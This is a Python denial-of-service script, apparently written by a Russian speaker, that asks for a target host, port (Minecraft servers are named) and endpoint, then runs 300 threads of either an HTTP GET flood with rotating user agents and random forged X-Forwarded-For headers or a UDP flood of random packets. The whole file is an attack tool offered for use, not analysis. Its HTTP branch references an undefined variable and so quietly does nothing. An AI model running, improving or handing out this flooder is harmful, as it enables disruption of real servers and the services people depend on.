import socket
import random
import threading
import sys
from queue import Queue
from datetime import datetime

user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_4 like Mac OS X)",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36"
]

referers = [
    "https://google.com/",
    "https://bing.com/search?q=",
    "https://duckduckgo.com/?q="
]


def generate_packet():
    packet_size = random.randint(512, 1500)
    return random._urandom(packet_size)


def attack():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(random.uniform(3.0, 6.0))

            # Случайные заголовки
            user_agent = random.choice(user_agents)
            referer = random.choice(referers)

            s.connect((target, port))
            s.sendto(
                f"GET /{endpoint} HTTP/1.1\r\n"
                f"Host: {fake_ip}\r\n"
                f"User-Agent: {user_agent}\r\n"
                f"Referer: {referer}\r\n"
                f"X-Forwarded-For: {random_ip()}\r\n\r\n".encode(),
                (target, port)
            )

            s.close()
        except Exception:
            pass


def udp_attack():
    while True:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

            data = generate_packet()
            sock.sendto(data, (target, port))

            sock.setsockopt(socket.IPPROTO_IP, socket.IP_TOS, 0x18)  # Приоритет пакета
            sock.close()
        except Exception:
            pass


def random_ip():
    return f"{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(0, 255)}"


class ThreadManager:
    def __init__(self):
        self.threads = []

    def start_threads(self, target_func, count=300):
        for _ in range(count):
            thread = threading.Thread(target=target_func)
            thread.daemon = True
            thread.start()
            self.threads.append(thread)


if __name__ == "__main__":
    target = input("IP/domain of target: ")
    port = int(input("Port (80/443 for HTTP, 25565 for Minecraft server): "))
    endpoint = input("End point (as an example /api (you can leave a blank empty): ") or "/"

    manager = ThreadManager()

    print(f"Loading attack on: {target}:{port} с {datetime.now().strftime('%H:%M:%S')}")

    attack_type = input("Choose type (1 - HTTP Flood; 2 - UDP Flood): ")

    if attack_type == '1':
        manager.start_threads(attack)
    else:
        manager.start_threads(udp_attack)

    try:
        while True:
            pass
    except KeyboardInterrupt:
        print("Attack stopped")
